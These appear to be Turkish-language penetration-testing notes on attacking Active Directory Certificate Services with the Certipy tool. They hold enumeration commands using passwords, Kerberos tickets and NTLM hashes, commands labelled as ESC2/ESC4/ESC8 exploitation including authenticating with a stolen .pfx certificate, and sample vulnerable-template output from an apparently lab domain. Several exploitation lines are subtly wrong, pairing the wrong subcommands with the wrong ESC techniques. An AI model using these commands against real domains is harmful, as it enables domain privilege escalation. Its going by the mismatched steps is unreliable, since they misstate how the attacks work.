
# Domain Admin veya CA okuma izni olan hesapla
certipy-ad find -u 'username@domain' -p 'Password123' -dc-ip 10.10.10.10
certipy-ad find -u 'username@domain' -p 'Summer20!!' -dc-ip 10.11.1.10 -stdout

# Kerberos bileti ile (TGT gerekir)
certipy-ad find -dc-ip 10.10.10.10 -k

# NTLM hash ile
certipy-ad find -u 'username@domain' -hashes ':a1b2c3d4e5f6...' -dc-ip 10.10.10.10

=======================================================================================================================================================================

# Yalnızca etkin şablonlar
certipy-ad find -enabled -u 'username@domain' -p 'pass' -dc-ip 10.10.10.10

# Yalnızca zafiyetli şablonlar (ESC1, ESC2, ESC4 yolları)
certipy-ad find -vulnerable -u 'username@domain' -p 'pass' -dc-ip 10.10.10.10
certipy-ad find -vulnerable -enabled -u 'username@domain' -p 'Summer20!!' -dc-ip 10.11.1.10

# Yalnızca DC üzerinden bilgi toplama (Web Enrollment olmadan)
certipy-ad find -dc-only -u 'username@domain' -p 'pass' -dc-ip 10.10.10.10

# OID'lerle detaylı bilgi
certipy-ad find -oids -u 'username@domain' -p 'pass' -dc-ip 10.10.10.10

=======================================================================================================================================================================

# ESC2 için relay/istismar
certipy-ad relay -u 'username@domain' -p 'Summer20!!' 

# ESC4 için şablon düzenleme
certipy-ad auth -u 'username@domain' -p 'newpass' -template VulnerableTemplate

# ESC8 için DA kimlik doğrulaması
certipy-ad auth -pfx ./user.pfx -username username@domain

=======================================================================================================================================================================

Template Name                       : User ===================================== Çok önemli
    Display Name                        : User
    Certificate Authorities             : inlanefreight-CA01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireUpn
                                          SubjectAltRequireEmail
                                          SubjectRequireEmail
                                          SubjectRequireDirectoryPath
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
                                          AutoEnrollment
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Encrypting File System
                                          Secure Email
                                          Client Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 1
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-04-28T17:11:06+00:00
    Template Last Modified              : 2025-04-28T17:11:06+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : INLANEFREIGHT.LOCAL\Domain Admins
                                          INLANEFREIGHT.LOCAL\Domain Users
                                          INLANEFREIGHT.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : INLANEFREIGHT.LOCAL\Enterprise Admins
        Full Control Principals         : INLANEFREIGHT.LOCAL\Domain Admins
                                          INLANEFREIGHT.LOCAL\Enterprise Admins
        Write Owner Principals          : INLANEFREIGHT.LOCAL\Domain Admins
                                          INLANEFREIGHT.LOCAL\Enterprise Admins
        Write Dacl Principals           : INLANEFREIGHT.LOCAL\Domain Admins
                                          INLANEFREIGHT.LOCAL\Enterprise Admins
        Write Property Enroll           : INLANEFREIGHT.LOCAL\Domain Admins
                                          INLANEFREIGHT.LOCAL\Domain Users
                                          INLANEFREIGHT.LOCAL\Enterprise Admins


| Şablon               | Gerçek Hayatta | Risk |
| -------------------- | ------------ | ------- |
| **User**             | 10/10        | 🔥🔥🔥 |
| **Machine**          | 9/10         | 🔥🔥    |
| **DomainController** | 9/10         | 🔥🔥    |
| **Custom WebServer** | 8/10         | 🔥🔥🔥  |
| **SubCA**            | 3/10         | ☠️      |
| **Enrollment Agent** | 4/10         | ☠️      |
